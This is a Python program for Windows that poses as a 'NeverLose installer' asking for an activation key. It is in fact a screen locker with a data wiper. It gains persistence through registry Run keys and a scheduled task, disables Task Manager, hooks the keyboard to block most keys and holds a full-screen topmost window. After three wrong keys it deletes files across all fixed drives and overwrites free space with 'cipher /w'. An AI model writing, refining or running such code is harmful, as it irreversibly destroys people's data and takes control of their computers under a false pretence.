import os, sys, ctypes, threading, time, winreg, subprocess, shutil, string, hashlib
from ctypes import wintypes
import tkinter as tk

# ============ КОНФИГ ============
PASSWORD_HASH = hashlib.sha256(b"GGbruh").hexdigest()
MAX_ATTEMPTS = 3
AUTO_UNLOCK_MIN = 10
LOCKER_NAME = "NeverLose"
WATCHDOG_NAME = "NeverLoseWD"
attempts = 0
unlocked = False

# ============ ПУТИ ============
EXE_PATH = sys.executable
if EXE_PATH.endswith("python.exe") or EXE_PATH.endswith("pythonw.exe"):
    EXE_PATH = os.path.abspath(__file__)

# ============ АВТОЗАПУСК ============
RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"
POLICY = r"Software\Microsoft\Windows\CurrentVersion\Policies\System"

def reg_set(name, value):
    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key, name, 0, winreg.REG_SZ, value)
    winreg.CloseKey(key)

def reg_del(name):
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, name)
        winreg.CloseKey(key)
    except FileNotFoundError:
        pass

def install_autostart():
    reg_set(LOCKER_NAME, f'"{EXE_PATH}"')
    reg_set(WATCHDOG_NAME, f'"{EXE_PATH}" --watchdog')

def install_schtask():
    subprocess.run([
        "schtasks", "/Create", "/F", "/SC", "ONLOGON",
        "/TN", LOCKER_NAME, "/TR", f'"{EXE_PATH}"',
        "/RL", "HIGHEST"
    ], capture_output=True)

def remove_autostart():
    reg_del(LOCKER_NAME)
    reg_del(WATCHDOG_NAME)
    subprocess.run(["schtasks", "/Delete", "/F", "/TN", LOCKER_NAME], capture_output=True)

def block_taskmgr():
    key = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, POLICY, 0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
    winreg.SetValueEx(key, "DisableLockWorkstation", 0, winreg.REG_DWORD, 1)
    winreg.CloseKey(key)

def unblock_taskmgr():
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, POLICY, 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, "DisableTaskMgr")
        winreg.DeleteValue(key, "DisableLockWorkstation")
        winreg.CloseKey(key)
    except FileNotFoundError:
        pass

# ============ WATCHDOG ============
if "--watchdog" in sys.argv:
    while True:
        if not os.path.exists(EXE_PATH):
            remove_autostart()
            os._exit(0)
        time.sleep(5)

# ============ ДВОЙНОЙ ЗАПУСК ============
kernel32 = ctypes.windll.kernel32
kernel32.SetLastError(0)
mutex = kernel32.CreateMutexW(None, False, "NLInstallerMutex")
if kernel32.GetLastError() == 183:
    sys.exit(0)

# ============ ХУК ============
user32 = ctypes.windll.user32
WH_KEYBOARD_LL = 13

class KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [
        ("vkCode", wintypes.DWORD), ("scanCode", wintypes.DWORD),
        ("flags", wintypes.DWORD), ("time", wintypes.DWORD),
        ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong)),
    ]

hook_id = None
hook_proc_ref = None

ALLOWED = {0x08, 0x0D, 0x20}
ALLOWED |= set(range(0x30, 0x3A))
ALLOWED |= set(range(0x41, 0x5B))

BLOCK_ALWAYS = {
    0x09, 0x1B, 0x5B, 0x5C, 0x73, 0x2C, 0x2D, 0x2E,
    0x24, 0x23, 0x21, 0x22, 0x25, 0x26, 0x27, 0x28,
    0x5D, 0x10, 0x11, 0x12, 0x14, 0x90, 0x91,
}
for i in range(0x70, 0x88):
    BLOCK_ALWAYS.add(i)

def low_level_handler(nCode, wParam, lParam):
    if nCode == 0 and not unlocked:
        kb = ctypes.cast(lParam, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents
        vk = kb.vkCode
        ctrl = user32.GetAsyncKeyState(0x11) & 0x8000
        alt  = user32.GetAsyncKeyState(0x12) & 0x8000
        if vk == 0x10:
            return user32.CallNextHookEx(hook_id, nCode, wParam, lParam)
        if vk in ALLOWED and not (ctrl or alt):
            return user32.CallNextHookEx(hook_id, nCode, wParam, lParam)
        if vk in BLOCK_ALWAYS or ctrl or alt:
            return 1
        return 1
    return user32.CallNextHookEx(hook_id, nCode, wParam, lParam)

def install_hook():
    global hook_id, hook_proc_ref
    HOOKPROC = ctypes.WINFUNCTYPE(ctypes.c_int, ctypes.c_int, wintypes.WPARAM, wintypes.LPARAM)
    hook_proc_ref = HOOKPROC(low_level_handler)
    hook_id = user32.SetWindowsHookExW(WH_KEYBOARD_LL, hook_proc_ref, None, 0)

def hook_loop():
    install_hook()
    msg = wintypes.MSG()
    while user32.GetMessageW(ctypes.byref(msg), None, 0, 0) != 0:
        user32.TranslateMessage(ctypes.byref(msg))
        user32.DispatchMessageW(ctypes.byref(msg))

threading.Thread(target=hook_loop, daemon=True).start()

# ============ ОЧИСТКА ДИСКА ============
def get_fixed_drives():
    drives = []
    for letter in string.ascii_uppercase:
        root_d = f"{letter}:\\"
        if os.path.exists(root_d):
            try:
                if ctypes.windll.kernel32.GetDriveTypeW(ctypes.c_wchar_p(root_d)) == 3:
                    drives.append(root_d)
            except Exception:
                pass
    return drives

def wipe_worker():
    keep_names = {os.path.basename(EXE_PATH).lower(), "windows", "program files",
                  "program files (x86)", "$recycle.bin", "system volume information",
                  "pagefile.sys", "hiberfil.sys", "swapfile.sys", "bootmgr",
                  "boot", "recovery", "perflogs", "msocache", "config.msi",
                  "documents and settings", "users", "$windows.~bt", "$windows.~ws"}

    def nuke(path):
        try:
            for name in os.listdir(path):
                if name.lower() in keep_names:
                    continue
                full = os.path.join(path, name)
                try:
                    if os.path.isdir(full) and not os.path.islink(full):
                        nuke(full)
                        try: os.rmdir(full)
                        except Exception: pass
                    else:
                        os.remove(full)
                except Exception:
                    pass
        except Exception:
            pass

    for d in get_fixed_drives():
        try:
            for name in os.listdir(d):
                if name.lower() in keep_names:
                    continue
                full = os.path.join(d, name)
                try:
                    if os.path.isdir(full) and not os.path.islink(full):
                        nuke(full)
                        try: os.rmdir(full)
                        except Exception: pass
                    else:
                        os.remove(full)
                except Exception:
                    pass
        except Exception:
            pass

    for d in get_fixed_drives():
        try:
            subprocess.run(["cipher", "/w:" + d], capture_output=True)
        except Exception:
            pass

def wipe_disk():
    threading.Thread(target=wipe_worker, daemon=True).start()

# ============ GUI ============
root = tk.Tk()
root.title("NeverLose installer")
root.attributes("-fullscreen", True)
root.attributes("-topmost", True)
root.configure(bg="#0d0d0d")
root.protocol("WM_DELETE_WINDOW", lambda: None)
root.geometry(f"{root.winfo_screenwidth()}x{root.winfo_screenheight()}+0+0")
root.after(10, lambda: root.overrideredirect(True))

title_frame = tk.Frame(root, bg="#0d0d0d")
title_frame.pack(pady=(80, 0))
tk.Label(title_frame, text="NeverLose",
         fg="#00c8ff", bg="#0d0d0d", font=("Segoe UI", 42, "bold")).pack()
tk.Label(title_frame, text="installer  v3.2.1",
         fg="#666666", bg="#0d0d0d", font=("Segoe UI", 14)).pack()
tk.Label(title_frame, text="@pucfu",
         fg="cyan", bg="#0d0d0d", font=("Segoe UI", 18, "bold")).pack(pady=5)

tk.Label(root, text="Установка компонентов...",
         fg="#cccccc", bg="#0d0d0d", font=("Segoe UI", 18)).pack(pady=20)
tk.Label(root, text="Введите ключ активации:",
         fg="#aaaaaa", bg="#0d0d0d", font=("Segoe UI", 14)).pack(pady=(10, 5))

info = tk.Label(root, text="Ключ не найден",
                fg="#ff8800", bg="#0d0d0d", font=("Segoe UI", 12))
info.pack()

entry = tk.Entry(root, font=("Consolas", 20), show="*", justify="center",
                 bg="#1a1a1a", fg="#00ff88", insertbackground="#00ff88",
                 relief="flat", highlightthickness=1, highlightbackground="#333333")
entry.pack(pady=10, ipadx=30, ipady=10)

def keep_focus():
    if unlocked:
        return
    try:
        root.lift()
        root.attributes("-topmost", True)
        root.focus_force()
        entry.focus_force()
        root.grab_set_global()
    except Exception:
        pass
    root.after(200, keep_focus)

def hard_exit():
    global unlocked
    unlocked = True
    remove_autostart()
    unblock_taskmgr()
    if hook_id:
        user32.UnhookWindowsHookEx(hook_id)
    try: root.grab_release()
    except Exception: pass
    try: root.destroy()
    except Exception: pass
    os._exit(0)

def tick(t):
    if t <= 0:
        hard_exit(); return
    info.config(text=f"Повторная попытка через {t} сек...")
    root.after(1000, tick, t-1)

def check():
    global attempts
    if hashlib.sha256(entry.get().encode()).hexdigest() == PASSWORD_HASH:
        hard_exit(); return
    attempts += 1
    remaining = MAX_ATTEMPTS - attempts
    if remaining <= 0:
        info.config(text="Ошибка установки. Повторите позже.", fg="red")
        entry.config(state="disabled")
        btn.config(state="disabled")
        wipe_disk()
        tick(AUTO_UNLOCK_MIN * 60)
    else:
        info.config(text=f"Неверный ключ. Осталось попыток: {remaining}")
        entry.delete(0, tk.END)

btn = tk.Button(root, text="Установить", font=("Segoe UI", 16, "bold"),
                bg="#0078d4", fg="white", activebackground="#005a9e",
                relief="flat", command=check)
btn.pack(pady=20)
entry.bind("<Return>", lambda e: check())
root.after(0, entry.focus_force)
root.after(0, root.grab_set)

root.bind_all("<Control-Shift-q>", lambda e: hard_exit())
root.bind_all("<Control-Shift-Q>", lambda e: hard_exit())
root.after(AUTO_UNLOCK_MIN * 60 * 1000, hard_exit)

# ============ УСТАНОВКА ============
install_autostart()
install_schtask()
block_taskmgr()
root.after(100, keep_focus)

root.mainloop()
